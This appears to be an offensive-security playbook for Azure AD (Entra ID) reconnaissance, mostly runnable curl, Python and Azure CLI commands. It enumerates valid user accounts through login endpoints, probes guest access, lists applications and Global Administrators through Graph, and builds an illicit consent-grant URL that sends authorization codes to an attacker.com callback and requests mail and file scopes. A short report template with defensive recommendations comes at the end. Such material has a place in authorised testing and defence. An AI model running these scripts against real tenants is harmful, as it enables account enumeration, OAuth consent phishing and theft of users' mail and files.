# Azure Active Directory Reconnaissance — Tenant Enumeration & Consent Abuse

## Overview
Comprehensive playbook for Azure Active Directory (Entra ID) reconnaissance and security
testing. Covers tenant identification via login.microsoftonline.com, user enumeration through
autologon and login endpoints, guest access policy assessment, application and service
principal enumeration, and consent grant abuse for privilege escalation. Azure AD is the
identity backbone for Microsoft 365 and Azure — misconfigurations here affect the entire
organization.

## Prerequisites
```bash
apt-get update && apt-get install -y curl jq
pip install roadrecon roadlib azure-cli
mkdir -p /workspace/output
export TARGET_DOMAIN="target.com"
export TENANT_ID=""
```

---

## Phase 1: Tenant Discovery & Enumeration

```bash
# Get tenant ID from OpenID configuration
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/.well-known/openid-configuration" \
  | jq -r '.token_endpoint' | grep -oE '[a-f0-9-]{36}' \
  | tee /workspace/output/${TARGET_DOMAIN}_azure_tenant_id.txt

# Full OpenID configuration
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/.well-known/openid-configuration" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_openid.txt

# Alternative tenant discovery
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/v2.0/.well-known/openid-configuration" \
  | python3 -m json.tool

# Check tenant existence and type
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=user@${TARGET_DOMAIN}&xml=1" \
  | tee /workspace/output/${TARGET_DOMAIN}_azure_realm.txt

# Parse federation info
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=user@${TARGET_DOMAIN}&json=1" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_realm_json.txt

# Check NameSpaceType: Managed = cloud-only, Federated = on-prem AD synced
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=user@${TARGET_DOMAIN}&json=1" \
  | jq -r '.NameSpaceType'

# Tenant brand information
export TENANT_ID=$(cat /workspace/output/${TARGET_DOMAIN}_azure_tenant_id.txt)
curl -s "https://login.microsoftonline.com/${TENANT_ID}/v2.0/.well-known/openid-configuration" \
  | python3 -m json.tool

# Check for custom branding (may reveal internal names)
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/realmDiscovery.srf" 2>/dev/null

# Enumerate all domains associated with tenant
curl -s "https://autodiscover-s.outlook.com/autodiscover/autodiscover.svc" \
  -H "Content-Type: text/xml" \
  -d "<?xml version='1.0'?><Autodiscover xmlns='http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006'><Request><EMailAddress>test@${TARGET_DOMAIN}</EMailAddress><AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a</AcceptableResponseSchema></Request></Autodiscover>" \
  2>/dev/null | head -30
```

---

## Phase 2: User Enumeration via Login Endpoints

```bash
# Method 1: autologon.microsoftazuread-sso.com endpoint
# Returns different status for valid vs invalid users
python3 -c "
import requests
import json

domain = '${TARGET_DOMAIN}'
usernames = ['admin', 'administrator', 'user', 'test', 'info', 'contact',
             'support', 'help', 'sales', 'hr', 'it', 'finance', 'ceo',
             'cto', 'cfo', 'dev', 'developer', 'operations', 'security',
             'service', 'noreply', 'postmaster', 'webmaster']

url = 'https://autologon.microsoftazuread-sso.com/${TARGET_DOMAIN}/winauth/trust/2005/usernamemixed'
valid_users = []

for user in usernames:
    email = f'{user}@{domain}'
    data = f'''<?xml version=\"1.0\" encoding=\"UTF-8\"?>
    <s:Envelope xmlns:s=\"http://www.w3.org/2003/05/soap-envelope\"
                xmlns:a=\"http://www.w3.org/2005/08/addressing\"
                xmlns:u=\"http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd\">
      <s:Body><trust:RequestSecurityToken xmlns:trust=\"http://docs.oasis-open.org/ws-sx/ws-trust/200512\">
        <wsp:AppliesTo xmlns:wsp=\"http://schemas.xmlsoap.org/ws/2004/09/policy\">
          <a:EndpointReference><a:Address>urn:federation:MicrosoftOnline</a:Address></a:EndpointReference>
        </wsp:AppliesTo>
        <trust:KeyType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Bearer</trust:KeyType>
        <trust:RequestType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Issue</trust:RequestType>
      </trust:RequestSecurityToken></s:Body>
    </s:Envelope>'''
    
    try:
        headers = {'Content-Type': 'application/soap+xml; charset=utf-8',
                   'User-Agent': 'Mozilla/5.0'}
        r = requests.post(url, data=data, headers=headers, timeout=10)
        if 'AADSTS50034' not in r.text:  # user does not exist
            valid_users.append(email)
            print(f'VALID: {email}')
        else:
            print(f'INVALID: {email}')
    except Exception as e:
        print(f'ERROR: {email} - {e}')

print(f'\nValid users found: {len(valid_users)}')
for u in valid_users:
    print(f'  {u}')
" 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_user_enum.txt

# Method 2: GetCredentialType API
python3 -c "
import requests
import json

domain = '${TARGET_DOMAIN}'
url = 'https://login.microsoftonline.com/common/GetCredentialType'
usernames = ['admin', 'administrator', 'user', 'test', 'info', 'support',
             'hr', 'it', 'ceo', 'service', 'helpdesk', 'security']

for user in usernames:
    email = f'{user}@{domain}'
    body = {'Username': email, 'isOtherIdpSupported': True,
            'checkPhones': False, 'isRemoteNGCSupported': True,
            'isCookieBannerShown': False, 'isFidoSupported': True,
            'originalRequest': '', 'country': 'US', 'forceotclogin': False,
            'isExternalFederationDisallowed': False,
            'isRemoteConnectSupported': False, 'federationFlags': 0,
            'isSignup': False, 'flowToken': '', 'isAccessPassSupported': True}
    try:
        r = requests.post(url, json=body, timeout=10)
        data = r.json()
        if_exists = data.get('IfExistsResult', -1)
        throttle = data.get('ThrottleStatus', 0)
        # 0 = exists, 1 = not exists, 5/6 = exists (different IdP)
        status = 'EXISTS' if if_exists in [0, 5, 6] else 'NOT_FOUND'
        print(f'{status}: {email} (IfExistsResult={if_exists})')
    except Exception as e:
        print(f'ERROR: {email} - {e}')
" 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_getcredtype.txt
```

---

## Phase 3: Guest Access Policy Assessment

```bash
# Check if external guest access is allowed
# Try to authenticate as a guest user (B2B)
curl -s -X POST "https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/token" \
  -d "client_id=1b730954-1685-4b74-9bfd-dac224a7b894" \
  -d "scope=https://graph.microsoft.com/.default" \
  -d "grant_type=password" \
  -d "username=testguest@external.com" \
  -d "password=testpassword" 2>&1 \
  | jq -r '.error_description' | head -3

# Check Azure AD B2B settings via Graph (requires valid token)
# If you have a valid token:
# curl -s -H "Authorization: Bearer $TOKEN" \
#   "https://graph.microsoft.com/v1.0/policies/authorizationPolicy" | jq

# Check if self-service signup is enabled
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/authorize?\
client_id=1b730954-1685-4b74-9bfd-dac224a7b894&\
response_type=code&\
redirect_uri=https://login.microsoftonline.com/common/oauth2/nativeclient&\
scope=user.read&\
prompt=create" -D - 2>/dev/null | head -20

# Check Teams external access
curl -s "https://teams.microsoft.com/api/mt/part/emea-03/beta/users/searchV2?\
includeDLMembers=true&includeBots=true&enableGuest=true&source=allTrue&\
skypeTeamsInfo=true" \
  -H "Authorization: Bearer $TOKEN" 2>/dev/null

# Test SharePoint external sharing
curl -s "https://${TARGET_DOMAIN%%.*}.sharepoint.com/_api/SP.Sharing.SharingInformation" \
  2>/dev/null | head -20
```

---

## Phase 4: Application & Service Principal Enumeration

```bash
# With valid credentials, enumerate applications using Azure CLI
az login --username user@${TARGET_DOMAIN} --password 'password' 2>/dev/null

# List all registered applications
az ad app list --all --query '[].{Name:displayName, AppId:appId, SignInAudience:signInAudience}' \
  --output table 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_apps.txt

# List service principals
az ad sp list --all --query '[].{Name:displayName, AppId:appId, Type:servicePrincipalType}' \
  --output table 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_sps.txt

# Find apps with dangerous permissions (Graph API permissions)
az ad app list --all --query '[].{Name:displayName, AppId:appId, RequiredPermissions:requiredResourceAccess}' \
  --output json 2>/dev/null | python3 -c "
import json, sys
data = json.load(sys.stdin)
for app in data:
    perms = app.get('RequiredPermissions', []) or []
    for rra in perms:
        for access in rra.get('resourceAccess', []):
            if access.get('type') == 'Role':
                print(f\"APP: {app['Name']} ({app['AppId']}) - Application permission: {access['id']}\")
" | tee /workspace/output/${TARGET_DOMAIN}_azure_app_perms.txt

# Find apps with client secrets or certificates
az ad app list --all --query '[?passwordCredentials].{Name:displayName, AppId:appId}' \
  --output table 2>/dev/null

# ROADrecon for comprehensive AD enumeration
roadrecon auth -u user@${TARGET_DOMAIN} -p 'password' 2>/dev/null
roadrecon gather --mfa 2>/dev/null
roadrecon gui 2>/dev/null &

# Check for multi-tenant applications
az ad app list --all --query '[?signInAudience==`AzureADMultipleOrgs`].{Name:displayName, AppId:appId}' \
  --output table 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_multitenant.txt
```

---

## Phase 5: Consent Grant Abuse Testing

```bash
# Illicit consent grant attack
# Create malicious OAuth application URL that requests broad permissions

# Generate consent URL for common dangerous permissions
APP_ID="attacker-app-client-id"
REDIRECT_URI="https://attacker.com/callback"
SCOPES="User.Read Mail.Read Mail.Send Files.ReadWrite.All offline_access"

CONSENT_URL="https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/authorize?\
client_id=${APP_ID}&\
response_type=code&\
redirect_uri=${REDIRECT_URI}&\
scope=${SCOPES}&\
response_mode=query&\
prompt=consent"

echo "Consent Grant URL:"
echo "$CONSENT_URL" | tee /workspace/output/${TARGET_DOMAIN}_consent_url.txt

# Check if admin consent is required for the tenant
curl -s "https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/authorize?\
client_id=1b730954-1685-4b74-9bfd-dac224a7b894&\
response_type=code&\
redirect_uri=https://login.microsoftonline.com/common/oauth2/nativeclient&\
scope=user.read+mail.read&\
prompt=consent" -D - -o /dev/null 2>/dev/null | head -10

# List existing consent grants (requires auth)
az ad app permission list-grants --query '[].{App:clientId, Resource:resourceId, Scope:scope}' \
  --output table 2>/dev/null | tee /workspace/output/${TARGET_DOMAIN}_azure_consent_grants.txt

# Find apps with admin consent already granted
az ad sp list --all --query '[].{Name:displayName, AppId:appId}' --output json 2>/dev/null \
  | python3 -c "
import json, sys, subprocess
sps = json.load(sys.stdin)
for sp in sps[:50]:
    try:
        result = subprocess.run(['az', 'ad', 'app', 'permission', 'list',
            '--id', sp['AppId'], '--output', 'json'],
            capture_output=True, text=True, timeout=10)
        perms = json.loads(result.stdout)
        for p in perms:
            if p.get('expiryTime', '') and 'AllPrincipals' in str(p):
                print(f\"ADMIN CONSENT: {sp['Name']} ({sp['AppId']})\")
    except: pass
" 2>/dev/null

# Check for OAuth phishing protections
# Verify if the tenant blocks unverified apps
curl -s -X POST "https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/token" \
  -d "client_id=unregistered-fake-app-id" \
  -d "scope=user.read" \
  -d "grant_type=client_credentials" \
  -d "client_secret=fake-secret" 2>&1 \
  | jq -r '.error_description' | head -3

# Token extraction if consent was granted
# After user consents, exchange code for tokens
# curl -s -X POST "https://login.microsoftonline.com/${TARGET_DOMAIN}/oauth2/v2.0/token" \
#   -d "client_id=${APP_ID}" \
#   -d "scope=${SCOPES}" \
#   -d "code=${AUTH_CODE}" \
#   -d "redirect_uri=${REDIRECT_URI}" \
#   -d "grant_type=authorization_code" \
#   -d "client_secret=${CLIENT_SECRET}"
```

---

## Phase 6: Post-Authentication Reconnaissance

```bash
# With valid token, enumerate via Microsoft Graph API
TOKEN="<valid_access_token>"

# Get current user info
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/me" | python3 -m json.tool \
  | tee /workspace/output/${TARGET_DOMAIN}_azure_me.txt

# List all users
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/users?\$select=displayName,userPrincipalName,mail,jobTitle,department" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_all_users.txt

# List all groups
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/groups?\$select=displayName,description,groupTypes" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_groups.txt

# List directory roles (admin roles)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/directoryRoles" | python3 -m json.tool \
  | tee /workspace/output/${TARGET_DOMAIN}_azure_roles.txt

# Get Global Admin members
GA_ROLE_ID=$(curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/directoryRoles" \
  | jq -r '.value[] | select(.displayName=="Global Administrator") | .id')

curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/directoryRoles/${GA_ROLE_ID}/members" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_global_admins.txt

# Check conditional access policies
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_ca_policies.txt

# List OAuth2 permission grants
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://graph.microsoft.com/v1.0/oauth2PermissionGrants" \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_azure_oauth_grants.txt
```

---

## Report Template

```
# Azure AD Reconnaissance Report — [TARGET_DOMAIN]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of Azure AD security posture]

## Findings

### 1. Tenant Information
- Tenant ID: [GUID]
- Namespace Type: [Managed/Federated]
- Federation endpoint: [if federated]

### 2. User Enumeration
- Enumeration possible: [YES/NO]
- Method: [autologon/GetCredentialType]
- Valid users found: [count]
- Notable accounts: [list]

### 3. Guest Access
- Guest policy: [restrictive/permissive]
- External sharing: [enabled/disabled]
- Self-service signup: [enabled/disabled]

### 4. Applications
- Total apps: [count]
- Multi-tenant apps: [count]
- Apps with dangerous permissions: [count]
- Admin consent grants: [count]

### 5. Consent Grant Risk
- User consent allowed: [YES/NO]
- Admin consent required: [for all/some/none]
- Unverified app blocking: [enabled/disabled]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Disable user consent for applications — require admin approval
2. Block unverified publisher applications
3. Enable Conditional Access with MFA for all users
4. Restrict guest access policies (limit to invited guests only)
5. Review and revoke unnecessary admin consent grants
6. Disable legacy authentication protocols
7. Monitor sign-in logs for anomalous application consent
8. Implement Privileged Identity Management (PIM) for admin roles
```

---

## Pro Tips

1. **GetCredentialType** is the most reliable user enumeration — Microsoft has not fully mitigated it
2. **Federation metadata** reveals on-prem ADFS servers which may have their own vulnerabilities
3. **Consent grant attacks** are the Azure equivalent of phishing — users grant attackers access to their data
4. **ROADrecon** provides the most comprehensive Azure AD enumeration in a single tool
5. **Multi-tenant apps** can be used to access any Azure AD tenant that grants consent
6. **Conditional Access gaps** often exclude legacy protocols or specific apps — check for bypass paths

## Summary

Azure AD recon flow: discover tenant via OpenID config → identify namespace type (managed/federated) → enumerate users via autologon and GetCredentialType → assess guest access policies → enumerate applications and service principals → identify dangerous permission grants → test consent grant abuse → with valid credentials, enumerate users/groups/roles via Graph API → check for Global Admin accounts → review conditional access policies for gaps.
